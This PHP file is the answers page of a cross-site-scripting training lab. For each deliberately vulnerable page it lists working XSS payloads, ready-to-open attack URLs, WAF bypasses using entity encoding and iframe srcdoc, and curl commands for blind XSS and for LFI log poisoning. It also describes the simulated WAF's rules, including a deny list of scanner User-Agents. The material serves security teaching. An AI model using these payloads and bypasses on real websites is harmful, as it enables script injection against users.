<?php
/* Answers / cheat sheet for the real PHP sub-lab — every page, URL and payload. */
include "inc.php";
include "waf.php";
$base = site_base();

/* [title, bug, tag, payload, full_url_or_command] */
$rows = [
    ["Legacy search", 'Raw <code>echo $_GET["q"]</code> in the results line', "get",
     "<script>alert(1)</script>",
     $base . "/echo.php?" . http_build_query(["q" => "<script>alert(1)</script>"])],

    ["Order tracking", '<code>$_SERVER["PHP_SELF"]</code> echoed into a form action', "get",
     'append <code>/x"&gt;&lt;img src=x onerror=alert(1)&gt;</code> to the path',
     $base . '/self.php/x"><img src=x onerror=alert(1)>'],

    ["Guestbook", "<code>htmlspecialchars(…, ENT_COMPAT)</code> in a single-quoted attribute", "get",
     "x' onfocus='alert(1)' autofocus='x",
     $base . "/legacy.php?" . http_build_query(["msg" => "x' onfocus='alert(1)' autofocus='x"])],

    ["Product reviews", "<code>addslashes()</code> — quotes only, tags sail through", "get",
     "<img src=x onerror=alert(1)>",
     $base . "/sanitize.php?" . http_build_query(["msg" => "<img src=x onerror=alert(1)>"])],

    ["WAF demo — Level 1", "Blocks <code>&lt;script&gt;</code>, <code>alert()</code>, <code>eval()</code>; no event-handler rule", "get",
     "<svg/onload=confirm(1)>",
     $base . "/protected.php?" . http_build_query(["level" => "low", "q" => "<svg/onload=confirm(1)>"])],

    ["WAF demo — Level 2", "Adds every inline <code>on*=</code> handler and <code>confirm()</code>", "get",
     '&lt;iframe srcdoc="&lt;script&gt;prompt(1)&lt;/script&gt;"&gt;',
     $base . "/protected.php?" . http_build_query(["level" => "medium", "q" => '<iframe srcdoc="&lt;script&gt;prompt(1)&lt;/script&gt;">'])],

    ["WAF demo — Level 3", "Adds <code>prompt()</code>; entity-encode the call so the WAF sees bytes, the browser sees code", "get",
     '&lt;iframe srcdoc="&lt;script&gt;&amp;#x70;rompt(1)&lt;/script&gt;"&gt;',
     $base . "/protected.php?" . http_build_query(["level" => "high", "q" => '<iframe srcdoc="&lt;script&gt;&#x70;rompt(1)&lt;/script&gt;">'])],

    ["Comment box", "<code>strip_tags()</code> allowlist keeps whole tags (handlers included)", "get",
     "<img src=x onerror=alert(1)>",
     $base . "/strip_tags.php?" . http_build_query(["msg" => "<img src=x onerror=alert(1)>"])],

    ["Contact support", '<code>$_REQUEST</code> merges GET + POST + COOKIE', "get",
     "<img src=x onerror=alert(1)>",
     $base . "/request.php?" . http_build_query(["note" => "<img src=x onerror=alert(1)>"])],

    ["Activate account", "<code>onclick</code> from <code>$_GET</code> — click to fire", "click",
     "alert(1)",
     $base . "/handler.php?" . http_build_query(["msg" => "alert(1)"])],

    ["Visitor log → Staff console", "Blind XSS: the raw <code>User-Agent</code> is rendered in the staff console", "header",
     "UA: <img src=x onerror=alert(1)>",
     "curl -A '<img src=x onerror=alert(1)>' -X POST " . $base . "/ua.php\n# then open " . $base . "/admin.php"],

    ["News (LFI → log poisoning)", '<code>include("pages/".$_GET["page"].".php")</code> escapes <code>pages/</code>', "lfi",
     "UA: &lt;?php echo '&lt;script&gt;alert(1)&lt;/script&gt;'; ?&gt;",
     "curl -A \"<?php echo '<script>alert(1)</script>'; ?>\" -X POST " . $base . "/ua.php\n# then open " . $base . "/page.php?" . http_build_query(["page" => "../visitors.log"])],

    ["Live suggestions", "The query is placed inside an inline <code>&lt;script&gt;</code>; <code>&lt;/script&gt;</code> ends it regardless of JS quoting", "get",
     '";alert(1);//  ·  </script><script>alert(1)</script>',
     $base . "/script.php?" . http_build_query(["q" => '";alert(1);//', "level" => "low"])],

    ["Nova Assistant (max WAF)", "The assistant renders the shopper's message as trusted HTML; the hardest WAF inspects bytes, the browser decodes entities", "ai",
     '<iframe src=javas&#99;ript:parent[&apos;ale&apos;+&apos;rt&apos;](1)>',
     "curl -s -c c.txt -b c.txt -X POST --data-urlencode " . escapeshellarg('msg=<iframe src=javas&#99;ript:parent[&apos;ale&apos;+&apos;rt&apos;](1)>') . " " . $base . "/chat.php\n# then open " . $base . "/chat.php"],
];

page_top("Answers", "php-answers", "answers");
?>
<h1 style="margin-top:0">Answers — every page, URL and payload</h1>
<p class="lead">Click <b>📋 URL</b> to copy a ready-to-open URL or command. Query payloads
  are percent-encoded so <code>&amp;</code>, quotes and entities survive the clipboard.</p>

<div class="panel" style="margin-top:18px;padding:0;overflow:auto">
  <table>
    <thead><tr><th style="width:190px">Stageable page</th><th>Low</th><th>Medium</th><th>High</th></tr></thead>
    <tbody>
      <?php
      $ladder = [
          ["Legacy search", "echo.php?q=",
           "<img src=x onerror=alert(1)>", "<img src=x onerror=confirm(1)>",
           '<iframe srcdoc="&lt;script&gt;parent.eval(atob(\'YWxlcnQoMSk=\'))&lt;/script&gt;">'],
          ["Product reviews", "sanitize.php?msg=",
           "<script>alert(1)</script>", "<img src=x onerror=confirm(1)>",
           '<iframe srcdoc="&lt;script&gt;parent.eval(atob(\'YWxlcnQoMSk=\'))&lt;/script&gt;">'],
          ["Comment box", "strip_tags.php?msg=",
           "<img src=x onerror=alert(1)>", "<svg/onload=confirm(1)>",
           '<iframe srcdoc="&lt;script&gt;parent.eval(atob(\'YWxlcnQoMSk=\'))&lt;/script&gt;">'],
          ["Contact support", "request.php?note=",
           "<img src=x onerror=alert(1)>", "<img src=x onerror=confirm(1)>",
           '<iframe srcdoc="&lt;script&gt;parent.eval(atob(\'YWxlcnQoMSk=\'))&lt;/script&gt;">'],
          ["Activate account", "handler.php?msg=",
           "alert(1)", "confirm(1)", "&#97;lert(1)"],
          ["Live suggestions", "script.php?q=",
           '";alert(1);//', '</script><img src=x onerror=confirm(1)>',
           '</script><iframe srcdoc=&lt;script&gt;parent[&apos;ale&apos;+&apos;rt&apos;](1)&lt;/script&gt;>'],
      ];
      foreach ($ladder as $r):
      ?>
      <tr>
        <td><b><?php echo e($r[0]); ?></b><br>
          <code style="font-size:11px"><?php echo e($r[1]); ?></code></td>
        <?php foreach ([1, 2, 3] as $k): ?>
        <td>
          <code style="display:block;white-space:pre-wrap;margin-bottom:5px"><?php echo e($r[$k]); ?></code>
          <a class="ch-alt" href="<?php echo e($base . "/" . $r[1] . urlencode($r[$k]) . "&level=" . LAB_LEVELS[$k - 1]); ?>">Open <?php echo e(lab_level_label(LAB_LEVELS[$k - 1])); ?> →</a>
        </td>
        <?php endforeach; ?>
      </tr>
      <?php endforeach; ?>
    </tbody>
  </table>
</div>
<p class="note">Every storefront page follows the selected <b>Low / Medium / High</b> level
  (also on the <a href="lab.php">dashboard</a>): Low is the legacy bug, Medium blocks tags and
  JS URIs, High also strips <code>on*=</code> handlers and the dialog words — but never
  decodes HTML entities, so the <code>srcdoc</code> vector still reaches the browser.
  Technique pages (PHP_SELF, the ENT_COMPAT attribute, LFI) are single-stage.</p>

<div class="panel" style="margin-top:18px;padding:0;overflow:auto">
  <table>
    <thead><tr><th style="width:150px">Page</th><th>Bug</th><th style="width:290px">Payload</th><th style="width:90px"></th></tr></thead>
    <tbody>
      <?php foreach ($rows as $i => $r): ?>
      <tr>
        <td><span class="tag <?php echo e($r[2]); ?>"><?php echo e($r[2]); ?></span><br><b><?php echo e($r[0]); ?></b></td>
        <td><?php echo $r[1]; ?></td>
        <td>
          <code style="display:block;white-space:pre-wrap;margin-bottom:4px"><?php echo e($r[3]); ?></code>
          <code id="u-<?php echo $i; ?>" style="display:block;white-space:pre-wrap;font-size:11px;color:var(--muted)"><?php echo e($r[4]); ?></code>
        </td>
        <td><button class="copy" data-copy="u-<?php echo $i; ?>">📋 URL</button></td>
      </tr>
      <?php endforeach; ?>
    </tbody>
  </table>
</div>

<div class="panel" style="margin-top:18px">
  <h2>Three levels, three different categories</h2>
  <p class="muted">The levels are not the same blacklist made stronger. Each level changes
    what category of syntax is blocked, so the bypass changes category too.</p>
  <div class="level-doctrine">
    <?php foreach (["low", "medium", "high"] as $lvl): $p = waf_profile($lvl); ?>
    <div>
      <span><?php echo e($p["label"]); ?></span>
      <b><?php echo e($p["blocks"]); ?></b>
      <small class="muted" style="font-size:11px">bypass: <?php echo e($p["bypass"]); ?><br>
        <?php echo e($p["decodes"]); ?></small>
    </div>
    <?php endforeach; ?>
  </div>
</div>

<div class="panel" style="margin-top:18px">
  <h2>How NovaWAF works (levels 1–3)</h2>
  <p class="muted">Signature + anomaly scoring, like ModSecurity/CRS: every match adds
    points (critical 5 · error 4 · warning 2) and the request is denied once the score
    reaches <b>5</b>. Input is normalised first (NUL strip, URL-decode, comment/space
    folding; level 3 decodes twice). Blocks are real <b>403</b>s with a transaction id,
    matched rules and an <a href="waf-log.php">audit-log entry</a>.</p>
  <ul class="list">
    <li><b>Level 1 (Low)</b> — blocks <code>&lt;script&gt;</code>, <code>javascript:</code>,
      <code>alert()</code>, <code>eval()</code>, SQLi, LFI/RFI, RCE and CRLF. No
      event-handler rule, so an unnamed handler fires:
      <code>&lt;svg/onload=confirm(1)&gt;</code>.</li>
    <li><b>Level 2 (Medium)</b> — adds every inline <code>on*=</code> handler,
      <code>confirm()</code> and SQLi time/stacked tricks. Move the code into a tag the
      rules do not describe: <code>&lt;iframe srcdoc="…"&gt;</code>, where the HTML parser
      decodes the entities.</li>
    <li><b>Level 3 (High)</b> — adds <code>prompt()</code>, <code>data:text/html</code>,
      <code>&lt;object&gt;/&lt;embed&gt;/&lt;base&gt;</code> and <code>expression()</code>.
      Entity-encode the function name (<code>&amp;#x70;rompt</code>): the WAF inspects the
      bytes, the browser executes <code>prompt(1)</code>.</li>
    <li><b>All levels</b> — rule <code>913100</code> denies hostile scanner User-Agents
      (sqlmap, nikto, nuclei, nmap, masscan…). Burp and curl stay allowed for the lab.</li>
  </ul>
  <p class="note">The same engine inspects query strings, POST bodies and headers.
    Low-weight matches are shown even when the request is allowed — exactly what an
    operator would see in the audit log.</p>
</div>
<?php page_bottom(__FILE__); ?>
